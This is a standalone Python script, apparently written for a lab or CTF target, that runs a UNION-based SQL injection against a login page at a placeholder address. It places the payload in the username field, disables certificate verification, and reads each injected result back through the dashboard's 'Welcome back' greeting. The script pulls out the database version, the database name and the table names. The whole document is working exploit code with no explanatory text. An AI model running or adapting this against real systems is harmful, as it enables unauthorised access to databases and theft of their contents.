import sys,urllib.request,urllib.parse,ssl,re,http.cookiejar
U="https://<TARGET_IP>"
ctx=ssl.create_default_context(); ctx.check_hostname=False; ctx.verify_mode=ssl.CERT_NONE
def exfil(expr):
    cj=http.cookiejar.CookieJar()
    op=urllib.request.build_opener(urllib.request.HTTPSHandler(context=ctx),urllib.request.HTTPCookieProcessor(cj),urllib.request.HTTPRedirectHandler())
    user="' UNION SELECT 1,2,(%s),4,5-- -"%expr
    data=urllib.parse.urlencode({"username":user,"password":"x"}).encode()
    op.open(U+"/login.php",data,timeout=20)
    html=op.open(U+"/dashboard.php",timeout=20).read().decode(errors="replace")
    m=re.search(r"Welcome back,\s*([^<]*)",html)
    return (m.group(1).strip() if m else "(no greeting)")
for label,expr in [
    ("probe","0x414243"),
    ("version","version()"),
    ("db","database()"),
    ("tables","(SELECT group_concat(table_name SEPARATOR 0x7c) FROM information_schema.tables WHERE table_schema=database())"),
]:
    print(label,"=>",exfil(expr))
